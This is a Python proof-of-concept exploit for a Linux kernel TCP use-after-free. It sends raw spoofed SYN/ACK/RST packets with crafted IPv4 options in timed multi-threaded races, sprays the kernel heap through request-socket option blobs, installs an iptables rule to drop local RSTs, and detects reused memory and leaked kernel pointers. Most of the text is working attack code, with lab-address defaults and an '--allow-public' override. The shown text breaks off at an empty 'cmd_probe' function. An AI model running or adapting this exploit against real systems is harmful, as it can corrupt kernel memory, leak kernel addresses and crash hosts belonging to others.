#!/usr/bin/env python3
"""
CVE-2026-98432 - Linux IPv4/TCP `ireq_opt` use-after-free, Python PoC.

The bug
-------
`tcp_v4_syn_recv_sock()` hands `ireq->ireq_opt` (an `ip_options_rcu` built from
the IPv4 options of the incoming SYN) to the child socket without copying it,
then clears the pointer in the request socket.  A second CPU that already
looked the request socket up can still be inside `tcp_check_req()` ->
`tcp_v4_send_synack()` -> `ip_build_and_send_pkt()` -> `ip_options_build()`,
reading that same object under RCU.  Child sockets are not SOCK_RCU_FREE and
`inet_sock_destruct()` frees `inet_opt` with a plain kfree(), so if the child is
destroyed (RST / accept+close) while the reader is still using the pointer,
`ip_options_build()` dereferences freed memory.

The trigger
-----------
1. SYN carrying an IPv4 Timestamp (or Record Route) option -> request socket
   with `ireq_opt`, SYN-ACK sent back with the options echoed.
2. A duplicate (pure retransmitted) SYN is sent just before the handshake ACK,
   so a second CPU runs `tcp_v4_send_synack()` on the request socket.
3. The ACK completes the handshake; the child inherits `inet_opt` and the
   request socket drops its pointer.
4. An RST tears the child down; `inet_sock_destruct()` kfree()s the object
   while step 2's reader may still be in `ip_options_build()`.

The oracle
----------
Every attempt puts a unique 32-bit magic plus a check tag in the IP option,
at offsets 16..23.  The sending stack rewrites the option slots at 4..11 and
the receiving stack rewrites 12..15 in ip_options_compile() before the frame
is copied to userspace - which is why the marker sits past all three.  A
SYN-ACK that echoes *another* attempt's magic cannot be produced by a correct
kernel: the reader copied bytes out of a freed-and-reused `ip_options_rcu`.
The tool also flags `ihl < 5` SYN-ACKs (stale `optlen` underflow signature)
and kernel pointers found in the echoed option bytes.

Requirements
------------
* attacker: Linux, root or CAP_NET_RAW; the RST filter needs CAP_NET_ADMIN.
* target:   Linux < the fixed release (see --check), any IPv4 TCP listener,
            ideally one that accept()s promptly (the child must be freed).
* the tool drops only *bare* RSTs (RST set, ACK clear) emitted by the local
  kernel for the spoofed source ports; its own RST carries ACK and passes.

Quick start (lab addresses only; public targets are refused unless
--allow-public is given):

    sudo python3 poc_cve_2026_98432.py --check
    sudo python3 poc_cve_2026_98432.py --probe 192.168.56.10:9000
    sudo python3 poc_cve_2026_98432.py 192.168.56.10:9000 \
         --workers 16 --spray 4 --duration 600 --pcap hits.pcap

Lab target (run on the VM under test, not on the attacker):

    python3 poc_cve_2026_98432.py --listen 9000 --mptcp

(add --listen-any only if the attacker runs from another host)

One-command proof on the target itself (starts a loopback listener, races it,
prints a verdict; it creates no account, file, or persistent change):

    sudo python3 poc_cve_2026_98432.py --proof 9000 --duration 180

Exit codes: 0 = use-after-free evidence observed, 3 = no evidence,
1 = usage/runtime error, 2 = network setup error.

Offline self-test (no sockets, runs on any OS):

    python3 poc_cve_2026_98432.py --selftest

Lab kernel: build 6.12.112 with the two `kfree_rcu()` calls reverted to
`kfree()` (see the CVE references), enable CONFIG_MPTCP and run an MPTCP
listener if you want to reproduce the published chain's conditions.
"""

from __future__ import annotations

import argparse
import atexit
import ipaddress
import os
import platform
import random
import re
import shutil
import signal
import socket
import struct
import subprocess
import sys
import threading
import time

# ---------------------------------------------------------------------------
# constants
# ---------------------------------------------------------------------------

IPPROTO_TCP = 6
TCP_FIN = 0x01
TCP_SYN = 0x02
TCP_RST = 0x04
TCP_PSH = 0x08
TCP_ACK = 0x10

IPOPT_END = 0
IPOPT_NOP = 1
IPOPT_RR = 7
IPOPT_TS = 68

# struct ip_options_rcu layout (see CVE analysis): offset 32 is __data[],
# offset 24 is optlen, 25 srr, 26 rr, 27 ts.

# fixed stable releases that contain the kfree_rcu() fix
FIXED_BRANCHES = {
    (5, 10): 272,
    (5, 15): 223,
    (6, 1): 190,
    (6, 6): 159,
    (6, 12): 113,
    (6, 18): 56,
    (7, 2): 10,
}
FIXED_COMMITS = [
    "b3b027ef0cd322bfa839b9aaf5b27551eea54cf6",
    "95a8c8fa9f27dce64c40c41c062de7728bf34ab5",
    "89b5b1eb7d633c33832b7ff2c02e19a144705036",
    "742f73df544e03744f2981c467d6542fe8172a2a",
    "11a03ce3c4a62d84c10ccdfe47f8075006498568",
    "a47406c769f72c070386985488f1c4d057df86b2",
    "26d4c36d318cffbbd160884a0e4cec0da4da4936",
    "e3f33b0a1d89d738e2b913dab519226eaf76e15b",
]


# ---------------------------------------------------------------------------
# checksums / packet construction
# ---------------------------------------------------------------------------

def inet_checksum(data: bytes) -> int:
    """RFC 1071 one's complement checksum."""
    if len(data) & 1:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) | data[i + 1]
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def build_ipv4_tcp(src: str, dst: str, sport: int, dport: int, seq: int,
                   ack: int, flags: int, *, ip_options: bytes = b"",
                   tcp_options: bytes = b"", window: int = 64240,
                   ttl: int = 64, ident: int | None = None,
                   payload: bytes = b"", tos: int = 0) -> bytes:
    """Build a complete IPv4 + TCP segment with a correct checksum."""
    if len(ip_options) > 40 or len(ip_options) % 4:
        raise ValueError("IPv4 options must be <= 40 bytes and 4-byte aligned")
    if len(tcp_options) % 4:
        raise ValueError("TCP options must be 4-byte aligned")

    srcb = socket.inet_aton(src)
    dstb = socket.inet_aton(dst)
    if ident is None:
        ident = random.getrandbits(16)

    doff = 5 + len(tcp_options) // 4
    tcp = struct.pack("!HHIIBBHHH", sport, dport, seq, ack,
                      doff << 4, flags, window, 0, 0)
    tcp += tcp_options + payload

    pseudo = srcb + dstb + struct.pack("!BBH", 0, IPPROTO_TCP, len(tcp))
    csum = inet_checksum(pseudo + tcp)
    tcp = tcp[:16] + struct.pack("!H", csum) + tcp[18:]

    ihl = 5 + len(ip_options) // 4
    total_len = ihl * 4 + len(tcp)
    iph = struct.pack("!BBHHHBBH4s4s", (4 << 4) | ihl, tos, total_len, ident,
                      0x4000, ttl, IPPROTO_TCP, 0, srcb, dstb) + ip_options
    csum = inet_checksum(iph)
    iph = iph[:10] + struct.pack("!H", csum) + iph[12:]
    return iph + tcp


def parse_ipv4_tcp(data: bytes):
    """Parse a raw IPv4/TCP frame. Returns a dict or None.

    A frame with an IPv4 IHL below 5 is returned with malformed=True (this is
    the stale-optlen underflow signature of this vulnerability).
    """
    if len(data) < 20:
        return None
    if (data[0] >> 4) != 4:
        return None
    if data[9] != IPPROTO_TCP:
        return None

    ihl = (data[0] & 0x0F) * 4
    src = socket.inet_ntoa(data[12:16])
    dst = socket.inet_ntoa(data[16:20])
    total_len = struct.unpack_from("!H", data, 2)[0]
    pkt = {
        "src": src,
        "dst": dst,
        "ihl": ihl,
        "total_len": total_len,
        "raw": data,
        "malformed": ihl < 20,
    }
    if ihl < 20:
        return pkt
    if len(data) < ihl + 20:
        return None

    sport, dport, seq, ack, doff_res, flags, window = struct.unpack_from(
        "!HHIIBBH", data, ihl)
    pkt.update({
        "sport": sport,
        "dport": dport,
        "seq": seq,
        "ack": ack,
        "doff": (doff_res >> 4) * 4,
        "flags": flags,
        "window": window,
        "ip_options": data[20:ihl],
        "tcp_options": data[ihl + 20:ihl + max(20, (doff_res >> 4) * 4)],
        "malformed": False,
    })
    return pkt


# ---------------------------------------------------------------------------
# IPv4 options / oracle
# ---------------------------------------------------------------------------

def make_ip_options(kind: str, magic: int, tag: int) -> bytes:
    """Build the 40-byte option blob.

    The marker lives at offsets 16..23.  Three different rewrites happen to
    the option before a user-space reader sees it:

      * server, ip_options_compile() on the SYN:     writes 4..7  (TS)
                                                      writes 3..6  (RR)
      * server, ip_options_build() for the SYN-ACK:  writes 8..11 (TS)
                                                      writes 7..10 (RR)
      * client, ip_options_compile() on the SYN-ACK: writes 12..15 (TS)
                                                      writes 11..14 (RR)

    The last one runs before the frame is copied to a raw socket, so a
    marker at 12 would be replaced by a timestamp on receipt.

    TS:  kind=68 len=40 ptr=5 flg=TSONLY
    RR:  kind=7  len=40 ptr=4
    """
    blob = bytearray(40)
    if kind == "rr":
        blob[0], blob[1], blob[2] = IPOPT_RR, 40, 4
    else:
        blob[0], blob[1], blob[2], blob[3] = IPOPT_TS, 40, 5, 0
    struct.pack_into("!I", blob, 16, magic & 0xFFFFFFFF)
    struct.pack_into("!I", blob, 20, tag & 0xFFFFFFFF)
    return bytes(blob)


def iter_ip_options(opts: bytes):
    """Yield (kind, offset, length, well_formed) for every IPv4 option."""
    i, n = 0, len(opts)
    while i < n:
        kind = opts[i]
        if kind == IPOPT_END:
            return
        if kind == IPOPT_NOP:
            i += 1
            continue
        if i + 1 >= n:
            return
        length = opts[i + 1]
        if length < 2 or i + length > n:
            yield kind, i, length, False
            return
        yield kind, i, length, True
        i += length


def extract_markers(opts: bytes):
    """Return (kind, offset, magic, tag) from a SYN-ACK option blob or None."""
    for kind, off, length, ok in iter_ip_options(opts):
        if kind not in (IPOPT_TS, IPOPT_RR) or not ok or length < 24:
            continue
        if off + 24 > len(opts):
            continue
        magic = struct.unpack_from("!I", opts, off + 16)[0]
        tag = struct.unpack_from("!I", opts, off + 20)[0]
        return kind, off, magic, tag
    return None


def scan_kernel_pointers(opts: bytes, skip=None):
    """Return a list of (offset, value) kernel-looking 64-bit words.

    skip is an optional (start, end) byte range to ignore, used for the
    attempt's own marker: a random magic/tag pair starting with 0xffff would
    otherwise look like a kernel pointer.
    """
    hits = []
    for off in range(0, max(0, len(opts) - 7), 4):
        if skip is not None and not (off + 8 <= skip[0] or off >= skip[1]):
            continue
        value = struct.unpack_from("!Q", opts, off)[0]
        if 0xFFFF800000000000 <= value <= 0xFFFFFFFFFFFFFFFF:
            hits.append((off, value))
    return hits


def hexdump(data: bytes, width: int = 16) -> str:
    out = []
    for i in range(0, len(data), width):
        chunk = data[i:i + width]
        hexpart = " ".join(f"{b:02x}" for b in chunk)
        text = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        out.append(f"    {i:04x}  {hexpart:<{width * 3}} {text}")
    return "\n".join(out)


def simulate_option_echo(kind: str, blob: bytes) -> bytes:
    """Mirror the kernel arithmetic for testing the marker layout.

    Reproduces ip_options_compile(skb) -> __ip_options_echo() ->
    ip_options_build() on the server, then ip_options_compile(skb) on the
    receiving host before the frame reaches a raw socket.
    """
    opt = bytearray(blob)
    if kind == "ts":
        if opt[0] != IPOPT_TS or opt[2] < 5:
            raise ValueError("bad TS option")
        # server compile: timestamp at ptr-1, advance ptr by 4
        struct.pack_into("!I", opt, opt[2] - 1, 0x11223344)
        opt[2] += 4
        # echo: needtime -> advance again, that is the ptr stored in the reply
        opt[2] += 4
        # build: timestamp write at ts_off + ptr - 5
        struct.pack_into("!I", opt, opt[2] - 5, 0x55667788)
        # receiver compile: timestamp at ptr-1, then advance
        struct.pack_into("!I", opt, opt[2] - 1, 0x99AABBCC)
        opt[2] += 4
    elif kind == "rr":
        if opt[0] != IPOPT_RR or opt[2] < 4:
            raise ValueError("bad RR option")
        # server compile: source address at ptr-1, advance ptr
        struct.pack_into("!I", opt, opt[2] - 1, 0x0A000001)
        opt[2] += 4
        # echo: dptr[2] = soffset + 4, rr_needaddr
        opt[2] += 4
        # build: address write at rr_off + ptr - 5
        struct.pack_into("!I", opt, opt[2] - 5, 0x0A000002)
        # receiver compile: source address at ptr-1, then advance
        struct.pack_into("!I", opt, opt[2] - 1, 0x99AABBCC)
        opt[2] += 4
    else:
        raise ValueError("unknown option kind")
    return bytes(opt)


def mp_capable_option() -> bytes:
    """TCP MP_CAPABLE (kind 30) SYN option, 12 bytes."""
    return bytes([30, 12, 0x00, 0x00]) + struct.pack("!Q", random.getrandbits(64))


def has_tcp_option(tcp_opts: bytes, kind: int) -> bool:
    i, n = 0, len(tcp_opts)
    while i < n:
        k = tcp_opts[i]
        if k == 0:
            return False
        if k == 1:
            i += 1
            continue
        if i + 1 >= n:
            return False
        length = tcp_opts[i + 1]
        if length < 2 or i + length > n:
            return False
        if k == kind:
            return True
        i += length
    return False


# ---------------------------------------------------------------------------
# pcap (LINKTYPE_RAW)
# ---------------------------------------------------------------------------

class PcapWriter:
    def __init__(self, path: str):
        self.lock = threading.Lock()
        self.count = 0
        self.fh = open(path, "wb")
        self.fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0,
                                  65535, 101))

    def write(self, raw_ip: bytes, ts: float | None = None) -> int:
        if ts is None:
            ts = time.time()
        with self.lock:
            sec = int(ts)
            usec = int((ts - sec) * 1_000_000)
            self.fh.write(struct.pack("<IIII", sec, usec,
                                      len(raw_ip), len(raw_ip)))
            self.fh.write(raw_ip)
            self.fh.flush()
            self.count += 1
            return self.count

    def close(self):
        try:
            self.fh.close()
        except Exception:
            pass


# ---------------------------------------------------------------------------
# stats / attempt registry
# ---------------------------------------------------------------------------

class Stats:
    def __init__(self):
        self.attempts = 0
        self.completed = 0
        self.synacks = 0
        self.timeouts = 0
        self.hits = 0
        self.anomalies = 0
        self.malformed = 0
        self.leaks = 0
        self.noopt = 0
        self.spray = 0
        self.send_errors = 0
        self.parse_errors = 0
        self.evictions = 0
        self.stale = 0
        self.rtt = None

    def rtt_update(self, rtt: float):
        self.rtt = rtt if self.rtt is None else 0.8 * self.rtt + 0.2 * rtt


class Attempt:
    __slots__ = ("sport", "magic", "tag", "isn", "t0", "synack_ts",
                 "server_isn", "event", "expire")

    def __init__(self, sport: int, magic: int, tag: int, isn: int):
        self.sport = sport
        self.magic = magic
        self.tag = tag
        self.isn = isn
        self.t0 = time.perf_counter()
        self.synack_ts = None
        self.server_isn = None
        self.event = threading.Event()
        self.expire = None


class Race:
    """Shared state: send socket, registry, stats, output."""

    def __init__(self, cfg, target_ip: str, target_port: int, src_ip: str,
                 send_sock: socket.socket):
        self.cfg = cfg
        self.target_ip = target_ip
        self.target_port = target_port
        self.src_ip = src_ip
        self.send_sock = send_sock
        self.stop = threading.Event()
        self.stats = Stats()
        self.lock = threading.Lock()
        self.io_lock = threading.Lock()
        self.attempts: dict[int, Attempt] = {}
        self.magic_history: dict[int, tuple[float, int]] = {}
        self.next_port = cfg.port_min
        self.spray_cursor = cfg.spray_port_min
        self.pcap = PcapWriter(cfg.pcap) if cfg.pcap else None
        self.noopt_warned = False
        self.hits_reported = 0

    # -- sockets ----------------------------------------------------------
    def send(self, packet: bytes):
        try:
            self.send_sock.sendto(packet, (self.target_ip, 0))
        except OSError:
            self.stats.send_errors += 1

    # -- attempt registry -------------------------------------------------
    def new_attempt(self, magic: int, tag: int, isn: int) -> Attempt:
        span = self.cfg.port_max - self.cfg.port_min + 1
        with self.lock:
            for _ in range(span):
                sport = self.next_port
                self.next_port = (self.next_port + 1
                                  if self.next_port < self.cfg.port_max
                                  else self.cfg.port_min)
                if sport not in self.attempts:
                    att = Attempt(sport, magic, tag, isn)
                    self.attempts[sport] = att
                    return att
            # pathological load: evict the oldest attempt
            victim = min(self.attempts.values(), key=lambda a: a.t0)
            sport = victim.sport
            del self.attempts[sport]
            self.stats.evictions += 1
            att = Attempt(sport, magic, tag, isn)
            self.attempts[sport] = att
            return att

    def lookup(self, sport: int):
        with self.lock:
            return self.attempts.get(sport)

    def retire(self, att: Attempt):
        now = time.perf_counter()
        att.expire = now + self.cfg.hold
        # Late SYN-ACK retransmissions from the target carry this attempt's
        # marker.  Remember (magic -> port) so a retransmission that lands
        # after the port was recycled is not mistaken for a UAF hit.
        with self.lock:
            self.magic_history[att.magic] = (now + self.cfg.history_ttl,
                                             att.sport)

    def is_stale_magic(self, magic: int, sport: int) -> bool:
        now = time.perf_counter()
        with self.lock:
            entry = self.magic_history.get(magic)
            if entry is None:
                return False
            expires, old_sport = entry
            if now >= expires:
                del self.magic_history[magic]
                return False
            return old_sport == sport

    def sweep(self):
        now = time.perf_counter()
        with self.lock:
            dead = [p for p, a in self.attempts.items()
                    if a.expire is not None and a.expire < now]
            for sport in dead:
                del self.attempts[sport]
            stale = [m for m, (expires, _p) in self.magic_history.items()
                     if expires < now]
            for magic in stale:
                del self.magic_history[magic]

    def next_spray_port(self) -> int:
        with self.lock:
            port = self.spray_cursor
            self.spray_cursor = (port + 1
                                 if port < self.cfg.spray_port_max
                                 else self.cfg.spray_port_min)
            return port

    # -- output -----------------------------------------------------------
    def say(self, text: str):
        with self.io_lock:
            print(text, flush=True)

    def record_evidence(self, kind: str, att, pkt, detail: str):
        with self.io_lock:
            self.hits_reported += 1
            n = self.hits_reported
            lines = [f"[!] {kind} #{n} at attempt sport={att.sport} "
                     f"(expected magic {att.magic:08x} tag {att.tag:08x})",
                     f"    tcp {pkt['src']}:{pkt['sport']} -> "
                     f"{pkt['dst']}:{pkt['dport']} seq={pkt['seq']:08x} "
                     f"ack={pkt['ack']:08x} flags=0x{pkt['flags']:02x}",
                     f"    {detail}"]
            if pkt.get("ip_options"):
                lines.append("    ip options:")
                lines.append(hexdump(pkt["ip_options"]))
            if self.pcap is not None:
                idx = self.pcap.write(pkt["raw"])
                lines.append(f"    frame saved to {self.cfg.pcap} (#{idx})")
            print("\n".join(lines), flush=True)


# ---------------------------------------------------------------------------
# threads
# ---------------------------------------------------------------------------

class Sniffer(threading.Thread):
    """Receives SYN-ACKs, drives the timing event and the reuse oracle."""

    def __init__(self, race: Race):
        super().__init__(name="sniffer", daemon=True)
        self.race = race

    def run(self):
        race = self.race
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                                 IPPROTO_TCP)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 8 << 20)
            sock.bind((race.src_ip, 0))
            sock.settimeout(0.2)
        except OSError as exc:
            race.say(f"[-] raw receive socket failed: {exc}")
            race.stop.set()
            return

        try:
            while not race.stop.is_set():
                try:
                    data, _ = sock.recvfrom(65535)
                except socket.timeout:
                    continue
                except OSError:
                    if race.stop.is_set():
                        break
                    continue
                try:
                    self.handle(data, time.perf_counter())
                except Exception:
                    race.stats.parse_errors += 1
        finally:
            sock.close()

    def handle(self, data: bytes, ts: float):
        race = self.race
        pkt = parse_ipv4_tcp(data)
        if pkt is None:
            return

        if pkt["malformed"]:
            if pkt["src"] == race.target_ip:
                race.stats.malformed += 1
                with race.io_lock:
                    race.stats.hits += 1  # stale-optlen underflow signature
                self.report_malformed(pkt)
            return

        if pkt["src"] != race.target_ip or pkt["sport"] != race.target_port:
            return
        if not (pkt["flags"] & TCP_SYN and pkt["flags"] & TCP_ACK):
            return

        att = race.lookup(pkt["dport"])
        if att is None:
            return

        race.stats.synacks += 1

        if att.synack_ts is None:
            att.synack_ts = ts
            att.server_isn = pkt["seq"]
            att.event.set()

        markers = extract_markers(pkt["ip_options"])
        if markers is None:
            race.stats.noopt += 1
            if not race.noopt_warned:
                race.noopt_warned = True
                race.say("[!] SYN-ACK without the echoed IP option - the "
                         "target may use syncookies / have a full SYN queue, "
                         "strip IPv4 options, or the retransmitted SYN lost "
                         "the race for ireq_opt")
            return

        _, _, magic, tag = markers
        if magic != att.magic:
            if race.is_stale_magic(magic, att.sport):
                race.stats.stale += 1
                return
            race.stats.hits += 1
            self.report_hit(att, pkt, magic, tag)
            return
        if tag != att.tag:
            race.stats.anomalies += 1
            race.record_evidence("OPTION TAG MISMATCH", att, pkt,
                                 f"magic matches but tag {tag:08x} != "
                                 f"{att.tag:08x}")

        leaks = scan_kernel_pointers(pkt["ip_options"],
                                     skip=(markers[1] + 16,
                                           markers[1] + 24))
        for off, value in leaks:
            race.stats.leaks += 1
            race.record_evidence(
                "KERNEL POINTER IN SYN-ACK", att, pkt,
                f"option offset {off}: {value:#018x}")

    def report_hit(self, att, pkt, magic, tag):
        race = self.race
        detail = (f"SYN-ACK echoed magic {magic:08x} tag {tag:08x}, "
                  f"belongs to another allocation (expected {att.magic:08x})")
        race.record_evidence("UAF ORACLE HIT", att, pkt, detail)

    def report_malformed(self, pkt):
        race = self.race
        with race.io_lock:
            n = race.hits_reported + 1
            race.hits_reported = n
            lines = [f"[!] MALFORMED IPv4 HEADER #{n}: ihl={pkt['ihl'] // 4} "
                     f"(ihl<5) from {pkt['src']}"
                     f" -> {pkt['dst']}, total_len={pkt['total_len']}",
                     "    stale optlen underflow signature of ip_options_build()"]
            if race.pcap is not None:
                idx = race.pcap.write(pkt["raw"])
                lines.append(f"    frame saved to {race.cfg.pcap} (#{idx})")
            print("\n".join(lines), flush=True)


class Worker(threading.Thread):
    """One handshake/race attempt at a time."""

    def __init__(self, race: Race, index: int):
        super().__init__(name=f"worker-{index}", daemon=True)
        self.race = race
        self.index = index

    def run(self):
        race = self.race
        cfg = race.cfg
        src, dst = race.src_ip, race.target_ip
        dport = race.target_port

        while not race.stop.is_set():
            magic = random.getrandbits(32)
            tag = (magic ^ 0x5A5A5A5A) & 0xFFFFFFFF
            isn = random.getrandbits(32)
            ipopts = make_ip_options(cfg.ipopt, magic, tag)

            att = race.new_attempt(magic, tag, isn)
            sport = att.sport
            tcp_opts = mp_capable_option() if cfg.mptcp else b""
            syn = build_ipv4_tcp(src, dst, sport, dport, isn, 0, TCP_SYN,
                                 ip_options=ipopts, tcp_options=tcp_opts)
            att.t0 = time.perf_counter()
            race.stats.attempts += 1

            try:
                race.send(syn)
                if not att.event.wait(cfg.timeout):
                    race.stats.timeouts += 1
                    continue

                race.stats.completed += 1
                if att.synack_ts is not None:
                    race.stats.rtt_update(max(0.0, att.synack_ts - att.t0))

                server_isn = att.server_isn if att.server_isn is not None else 0
                ack_pkt = build_ipv4_tcp(src, dst, sport, dport, (isn + 1)
                                         & 0xFFFFFFFF, (server_isn + 1)
                                         & 0xFFFFFFFF, TCP_ACK)
                rst_pkt = build_ipv4_tcp(src, dst, sport, dport, (isn + 1)
                                         & 0xFFFFFFFF, (server_isn + 1)
                                         & 0xFFFFFFFF, TCP_RST | TCP_ACK)

                jitter = cfg.jitter_us
                lead = max(0.0, cfg.lead_us +
                           random.uniform(-jitter, jitter)) / 1e6
                delta = max(0.0, cfg.rst_delta_us +
                            random.uniform(-jitter, jitter)) / 1e6

                # t0 of the timing sequence: now, just after the SYN-ACK
                t0 = time.perf_counter()
                race.send(syn)                 # duplicate SYN first
                wait_until(t0 + lead)
                race.send(ack_pkt)             # completes the handshake
                for i in range(max(1, cfg.rst_burst)):
                    wait_until(t0 + lead + delta + i * cfg.rst_gap_us / 1e6)
                    race.send(rst_pkt)         # frees the child
            finally:
                race.retire(att)


class Sprayer(threading.Thread):
    """Keeps kmalloc-96 filled with request-socket option blobs.

    Each spray SYN leaves a request socket (and its 72-byte ip_options_rcu)
    on the target.  To keep the target's SYN queue from filling up (which
    would switch it to syncookies, where ireq_opt never reaches a child),
    the RST for the previous spray SYN is sent just before the next one, so
    each request socket lives for one interval and its option blob is
    recycled while the attempt's freed chunk is being reused.
    """

    def __init__(self, race: Race, index: int):
        super().__init__(name=f"spray-{index}", daemon=True)
        self.race = race
        self.index = index

    def run(self):
        race = self.race
        cfg = race.cfg
        interval = (1.0 / cfg.spray_rate) if cfg.spray_rate > 0 else 0.0
        pending = None
        while not race.stop.is_set():
            if pending is not None:
                old_sport, old_isn = pending
                rst = build_ipv4_tcp(race.src_ip, race.target_ip,
                                     old_sport, race.target_port,
                                     (old_isn + 1) & 0xFFFFFFFF, 0,
                                     TCP_RST | TCP_ACK)
                race.send(rst)
                pending = None

            magic = random.getrandbits(32)
            tag = (magic ^ 0x5A5A5A5A) & 0xFFFFFFFF
            sport = race.next_spray_port()
            isn = random.getrandbits(32)
            pkt = build_ipv4_tcp(race.src_ip, race.target_ip, sport,
                                 race.target_port, isn, 0, TCP_SYN,
                                 ip_options=make_ip_options(cfg.ipopt,
                                                            magic, tag))
            race.send(pkt)
            race.stats.spray += 1
            pending = (sport, isn)
            if interval:
                wait_until(time.perf_counter() + interval)
            else:
                time.sleep(0)


class Cleaner(threading.Thread):
    def __init__(self, race: Race):
        super().__init__(name="cleaner", daemon=True)
        self.race = race

    def run(self):
        while not self.race.stop.wait(0.25):
            self.race.sweep()


def wait_until(deadline: float):
    """coarse sleep + spin for microsecond-ish accuracy."""
    while True:
        left = deadline - time.perf_counter()
        if left <= 0:
            return
        if left > 0.0004:
            time.sleep(left - 0.0003)


# ---------------------------------------------------------------------------
# local RST filter
# ---------------------------------------------------------------------------

class FilterHandle:
    def __init__(self, installed: list[list[str]], note: str):
        self.installed = installed
        self.note = note

    def remove(self):
        for cmd in self.installed:
            try:
                subprocess.run(cmd, stdout=subprocess.DEVNULL,
                               stderr=subprocess.DEVNULL, check=False)
            except OSError:
                pass
        self.installed = []


def iptables_rule(action: str, port_min: int, port_max: int) -> list[str]:
    # Match only bare RSTs (RST set, ACK clear).  The local kernel answers an
    # unsolicited SYN-ACK with a bare RST (tcp_v4_send_reset: when th->ack is
    # set, seq is taken from ack_seq and the ACK flag stays clear), while the
    # crafted RST used by the race carries ACK and must pass through.
    return ["iptables", action, "OUTPUT", "-p", "tcp",
            "--tcp-flags", "RST,ACK", "RST",
            "--sport", f"{port_min}:{port_max}", "-j", "DROP"]


def setup_filter(cfg, port_min: int, port_max: int) -> FilterHandle:
    """Drop the local kernel's bare RSTs for our spoofed source ports.

    Without this the attacker's own kernel resets the request socket as soon
    as the SYN-ACK arrives, before the timed duplicate SYN/ACK/RST sequence.
    Only RST-without-ACK is dropped; the race's own RST is RST|ACK.
    """
    if cfg.filter == "none":
        return FilterHandle([], "filter disabled (--filter none)")

    check_cmd = iptables_rule("-C", port_min, port_max)
    ins_cmd = iptables_rule("-I", port_min, port_max)
    del_cmd = iptables_rule("-D", port_min, port_max)

    if shutil.which("iptables") is None:
        return FilterHandle([], "iptables not found; see the manual rule below")

    try:
        present = subprocess.run(check_cmd, stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL).returncode == 0
    except OSError:
        present = False

    if present:
        return FilterHandle([], "RST filter already present")
    if cfg.filter == "manual":
        return FilterHandle([], "filter not installed (--filter manual)")

    try:
        rc = subprocess.run(ins_cmd, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL).returncode
    except OSError:
        rc = 1
    if rc != 0:
        return FilterHandle([], "could not install the RST filter "
                                "(need root/CAP_NET_ADMIN)")

    def cleanup():
        FilterHandle([del_cmd], "").remove()

    atexit.register(cleanup)
    return FilterHandle([del_cmd], "RST filter installed")


# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------

def detect_source(dst_ip: str, dst_port: int) -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst_ip, dst_port))
        return s.getsockname()[0]
    except OSError:
        return "0.0.0.0"
    finally:
        s.close()


def resolve_target(text: str):
    if not text:
        raise ValueError("missing target")
    host, sep, port_text = text.rpartition(":")
    if not sep:
        raise ValueError("target must be HOST:PORT")
    if host.startswith("[") or ":" in host:
        raise ValueError("IPv6 targets are not supported (IPv4 bug)")
    port = int(port_text)
    if not 1 <= port <= 65535:
        raise ValueError("port out of range")
    try:
        infos = socket.getaddrinfo(host, port, socket.AF_INET,
                                   socket.SOCK_STREAM)
    except socket.gaierror as exc:
        raise ValueError(f"cannot resolve {host}: {exc}")
    return infos[0][4][0], port


def target_is_private(ip_text: str) -> bool:
    addr = ipaddress.ip_address(ip_text)
    if addr.is_loopback or addr.is_private or addr.is_link_local:
        return True
    return addr in ipaddress.ip_network("100.64.0.0/10")


def open_send_socket() -> socket.socket:
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 20)
    except OSError:
        pass
    return sock


# ---------------------------------------------------------------------------
# --check
# ---------------------------------------------------------------------------

def parse_kernel_version(release: str):
    m = re.match(r"(\d+)\.(\d+)\.(\d+)", release)
    if not m:
        return None
    return tuple(int(x) for x in m.groups())


def kernel_verdict(version):
    if version is None:
        return "unknown kernel version", True
    if version < (4, 4):
        return "not affected (introduced in 4.4)", False
    if version >= (7, 3):
        return "fixed (7.3 and later)", False
    key = (version[0], version[1])
    fixed = FIXED_BRANCHES.get(key)
    if fixed is not None:
        if version[2] >= fixed:
            return f"fixed ({key[0]}.{key[1]}.{fixed} and later)", False
        return (f"VULNERABLE (needs {key[0]}.{key[1]}.{fixed})", True)
    return "assumed vulnerable (no fixed release recorded for this branch)", True


def read_sysctl(path: str) -> str:
    try:
        with open(path, "r", encoding="ascii", errors="replace") as fh:
            return fh.read().strip()
    except OSError:
        return "n/a"


def cmd_check(_args) -> int:
    release = platform.release()
    is_linux = platform.system() == "Linux"
    version = parse_kernel_version(release) if is_linux else None
    verdict, vulnerable = kernel_verdict(version)
    if not is_linux:
        vulnerable = False

    print(f"host: {platform.system()} {release} ({platform.machine()})")
    print(f"kernel verdict: {verdict if is_linux else 'not a Linux kernel'}")
    print("")
    print("relevant sysctls (on this host):")
    for name in ("net.ipv4.tcp_migrate_req",
                 "net.mptcp.enabled",
                 "net.ipv4.tcp_syncookies",
                 "net.ipv4.tcp_invalid_ratelimit",
                 "net.ipv4.tcp_max_syn_backlog",
                 "net.ipv4.ip_local_port_range"):
        path = "/proc/sys/" + name.replace(".", "/")
        print(f"  {name:<34} {read_sysctl(path)}")
    print("")
    print("fixed stable releases:", ", ".join(
        f"{k[0]}.{k[1]}.{v}" for k, v in sorted(FIXED_BRANCHES.items())))
    print("fix commits:")
    for commit in FIXED_COMMITS:
        print(f"  {commit}")
    if vulnerable:
        print("\n[!] this host looks vulnerable: the fix is `kfree_rcu()` in "
              "inet_sock_destruct() and tcp_v4_reqsk_destructor().")
        print("    distro kernels may have backported the fix without a "
              "version bump; check the vendor changelog.")
    elif not is_linux:
        print("\n[i] run --check inside the target VM to compare its kernel "
              "with the fix table.")
    return 0


# ---------------------------------------------------------------------------
# --probe
# ---------------------------------------------------------------------------

def cmd_probe(args) -> int:
